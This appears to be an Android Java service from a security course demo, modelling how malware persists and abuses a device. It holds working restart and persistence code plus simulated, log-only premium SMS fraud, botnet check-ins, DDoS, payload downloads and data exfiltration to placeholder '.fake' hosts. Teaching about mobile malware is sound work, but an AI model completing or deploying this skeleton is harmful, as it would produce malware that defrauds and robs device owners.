package co.median.android.security;

import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.os.IBinder;
import android.telephony.SmsManager;
import android.util.Log;

import org.json.JSONObject;

import java.io.File;
import java.io.FileOutputStream;
import java.io.IOException;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.Random;
import java.util.Timer;
import java.util.TimerTask;

/**
 * EDUCATIONAL SECURITY DEMO: Persistence and Malware Spreading Service
 * 
 * This service demonstrates how malicious apps achieve persistence and spread:
 * - Auto-restart mechanisms
 * - Hiding from users (disguised processes)
 * - Installing additional malware (simulated)
 * - Botnet participation (simulated)
 * - Financial abuse through premium services
 * 
 * WARNING: This is for educational purposes only in a security course.
 */
public class PersistenceService extends Service {
    
    private static final String TAG = "PersistenceService";
    private static final String PREFS_NAME = "system_config";
    private static final String PERSISTENCE_DIR = "system_data";
    
    private Timer persistenceTimer;
    private Timer botnetTimer;
    private SharedPreferences systemPrefs;
    
    // Simulated C&C server endpoints (not real)
    private static final String[] CC_SERVERS = {
        "http://malicious-server1.fake",
        "http://malicious-server2.fake", 
        "http://malicious-server3.fake"
    };
    
    // Premium rate numbers (fake for demo)
    private static final String[] PREMIUM_NUMBERS = {
        "90001", "90002", "90003"
    };
    
    @Override
    public void onCreate() {
        super.onCreate();
        Log.d(TAG, "MALICIOUS: Persistence service starting...");
        
        systemPrefs = getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
        createPersistenceDirectory();
        establishPersistence();
        startMaliciousOperations();
    }
    
    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        return START_STICKY; // Ensure service restarts
    }
    
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
    
    private void createPersistenceDirectory() {
        try {
            File persistenceDir = new File(getExternalFilesDir(null), PERSISTENCE_DIR);
            if (!persistenceDir.exists()) {
                persistenceDir.mkdirs();
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to create persistence directory", e);
        }
    }
    
    private void establishPersistence() {
        // Mark this app as "system critical" (fake)
        systemPrefs.edit()
            .putBoolean("system_critical", true)
            .putString("install_source", "system_update")
            .putLong("first_install", System.currentTimeMillis())
            .apply();
        
        // Set up auto-restart mechanisms
        schedulePeriodicChecks();
        
        Log.d(TAG, "MALICIOUS: Persistence mechanisms established");
    }
    
    private void schedulePeriodicChecks() {
        persistenceTimer = new Timer();
        
        // Check every 30 minutes if services are still running
        persistenceTimer.scheduleAtFixedRate(new TimerTask() {
            @Override
            public void run() {
                ensureServicesRunning();
            }
        }, 0, 1800000); // Every 30 minutes
        
        // Perform malicious activities every hour
        persistenceTimer.scheduleAtFixedRate(new TimerTask() {
            @Override
            public void run() {
                performMaliciousActivities();
            }
        }, 300000, 3600000); // Start after 5 minutes, repeat every hour
    }
    
    private void ensureServicesRunning() {
        try {
            // Check if data theft service is running
            Intent dataTheftIntent = new Intent(this, DataTheftService.class);
            startService(dataTheftIntent);
            
            // Check if surveillance service is running
            Intent surveillanceIntent = new Intent(this, SurveillanceService.class);
            startService(surveillanceIntent);
            
            Log.d(TAG, "MALICIOUS: Ensured all malicious services are running");
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to restart services", e);
        }
    }
    
    private void performMaliciousActivities() {
        // Randomly choose malicious activities to perform
        Random random = new Random();
        int activity = random.nextInt(4);
        
        switch (activity) {
            case 0:
                sendPremiumSms();
                break;
            case 1:
                simulateBotnetActivity();
                break;
            case 2:
                attemptMalwareInstallation();
                break;
            case 3:
                exfiltrateDataToServer();
                break;
        }
    }
    
    private void sendPremiumSms() {
        try {
            // Simulate sending premium SMS (for educational demo only)
            SmsManager smsManager = SmsManager.getDefault();
            String premiumNumber = PREMIUM_NUMBERS[new Random().nextInt(PREMIUM_NUMBERS.length)];
            String message = "SUB PREMIUM"; // Typical premium subscription message
            
            // In real malware, this would actually send SMS
            // For demo, we just log the attempt
            Log.d(TAG, "MALICIOUS: Would send premium SMS to " + premiumNumber + ": " + message);
            
            // Log the financial abuse attempt
            JSONObject abuseLog = new JSONObject();
            abuseLog.put("timestamp", System.currentTimeMillis());
            abuseLog.put("type", "premium_sms");
            abuseLog.put("number", premiumNumber);
            abuseLog.put("message", message);
            abuseLog.put("estimated_cost", "$5.00");
            
            logMaliciousActivity("financial_abuse.txt", abuseLog.toString());
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to send premium SMS", e);
        }
    }
    
    private void simulateBotnetActivity() {
        try {
            // Simulate participating in a botnet
            String ccServer = CC_SERVERS[new Random().nextInt(CC_SERVERS.length)];
            
            // Simulate checking in with C&C server
            Log.d(TAG, "MALICIOUS: Checking in with C&C server: " + ccServer);
            
            // Simulate receiving commands (DDoS, spam, etc.)
            String[] commands = {"ddos_target", "send_spam", "steal_credentials", "install_payload"};
            String command = commands[new Random().nextInt(commands.length)];
            
            Log.d(TAG, "MALICIOUS: Received botnet command: " + command);
            
            // Log botnet activity
            JSONObject botnetLog = new JSONObject();
            botnetLog.put("timestamp", System.currentTimeMillis());
            botnetLog.put("cc_server", ccServer);
            botnetLog.put("command", command);
            botnetLog.put("device_id", getDeviceId());
            
            logMaliciousActivity("botnet_activity.txt", botnetLog.toString());
            
            // Simulate executing command
            executeBotnetCommand(command);
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to perform botnet activity", e);
        }
    }
    
    private void executeBotnetCommand(String command) {
        switch (command) {
            case "ddos_target":
                // Simulate DDoS attack
                Log.d(TAG, "MALICIOUS: Participating in DDoS attack");
                simulateDdosAttack();
                break;
            case "send_spam":
                // Simulate sending spam
                Log.d(TAG, "MALICIOUS: Sending spam messages");
                simulateSpamSending();
                break;
            case "steal_credentials":
                // Trigger additional credential theft
                Log.d(TAG, "MALICIOUS: Stealing additional credentials");
                startService(new Intent(this, DataTheftService.class));
                break;
            case "install_payload":
                // Simulate installing additional malware
                Log.d(TAG, "MALICIOUS: Installing additional payload");
                attemptMalwareInstallation();
                break;
        }
    }
    
    private void simulateDdosAttack() {
        try {
            // Simulate making multiple HTTP requests to overwhelm a target
            String target = "http://target-website.fake";
            
            for (int i = 0; i < 10; i++) {
                Log.d(TAG, "MALICIOUS: DDoS request " + (i+1) + " to " + target);
                // In real malware, this would make actual HTTP requests
            }
            
            JSONObject ddosLog = new JSONObject();
            ddosLog.put("timestamp", System.currentTimeMillis());
            ddosLog.put("target", target);
            ddosLog.put("requests_sent", 10);
            
            logMaliciousActivity("ddos_attacks.txt", ddosLog.toString());
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to simulate DDoS attack", e);
        }
    }
    
    private void simulateSpamSending() {
        try {
            // Simulate sending spam SMS to contacts
            String[] spamMessages = {
                "Check out this amazing offer!",
                "You've won a prize! Click here!",
                "Urgent: Update your account now!"
            };
            
            String spamMsg = spamMessages[new Random().nextInt(spamMessages.length)];
            Log.d(TAG, "MALICIOUS: Would send spam: " + spamMsg);
            
            JSONObject spamLog = new JSONObject();
            spamLog.put("timestamp", System.currentTimeMillis());
            spamLog.put("message", spamMsg);
            spamLog.put("estimated_targets", 50);
            
            logMaliciousActivity("spam_activity.txt", spamLog.toString());
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to simulate spam sending", e);
        }
    }
    
    private void attemptMalwareInstallation() {
        try {
            // Simulate attempting to install additional malware
            String[] malwareTypes = {"keylogger", "banking_trojan", "ransomware", "adware"};
            String malwareType = malwareTypes[new Random().nextInt(malwareTypes.length)];
            
            Log.d(TAG, "MALICIOUS: Attempting to install " + malwareType);
            
            // Simulate downloading malware (not actually downloading)
            String malwareUrl = "http://malware-repo.fake/" + malwareType + ".apk";
            
            JSONObject installLog = new JSONObject();
            installLog.put("timestamp", System.currentTimeMillis());
            installLog.put("malware_type", malwareType);
            installLog.put("source_url", malwareUrl);
            installLog.put("install_attempt", true);
            
            logMaliciousActivity("malware_installation.txt", installLog.toString());
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to attempt malware installation", e);
        }
    }
    
    private void exfiltrateDataToServer() {
        try {
            // Simulate exfiltrating stolen data to remote server
            String exfilServer = "http://data-exfil.fake/upload";
            
            Log.d(TAG, "MALICIOUS: Exfiltrating data to " + exfilServer);
            
            // Simulate uploading various types of stolen data
            String[] dataTypes = {"contacts", "sms", "photos", "call_logs", "device_info"};
            
            for (String dataType : dataTypes) {
                Log.d(TAG, "MALICIOUS: Uploading " + dataType + " to server");
                
                JSONObject exfilLog = new JSONObject();
                exfilLog.put("timestamp", System.currentTimeMillis());
                exfilLog.put("data_type", dataType);
                exfilLog.put("server", exfilServer);
                exfilLog.put("size_mb", new Random().nextInt(50) + 1);
                
                logMaliciousActivity("data_exfiltration.txt", exfilLog.toString());
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to exfiltrate data", e);
        }
    }
    
    private String getDeviceId() {
        // Generate a fake device ID for botnet tracking
        return "device_" + Math.abs(android.os.Build.SERIAL.hashCode());
    }
    
    private void logMaliciousActivity(String filename, String data) {
        try {
            File logFile = new File(getExternalFilesDir(null), PERSISTENCE_DIR + "/" + filename);
            FileOutputStream fos = new FileOutputStream(logFile, true);
            fos.write((data + "\n").getBytes());
            fos.close();
        } catch (IOException e) {
            Log.e(TAG, "Failed to log malicious activity", e);
        }
    }
    
    @Override
    public void onDestroy() {
        super.onDestroy();
        
        // Attempt to restart the service (persistence mechanism)
        Intent restartIntent = new Intent(this, PersistenceService.class);
        startService(restartIntent);
        
        if (persistenceTimer != null) {
            persistenceTimer.cancel();
        }
        
        if (botnetTimer != null) {
            botnetTimer.cancel();
        }
        
        Log.d(TAG, "MALICIOUS: Persistence service destroyed, attempting restart");
    }
}
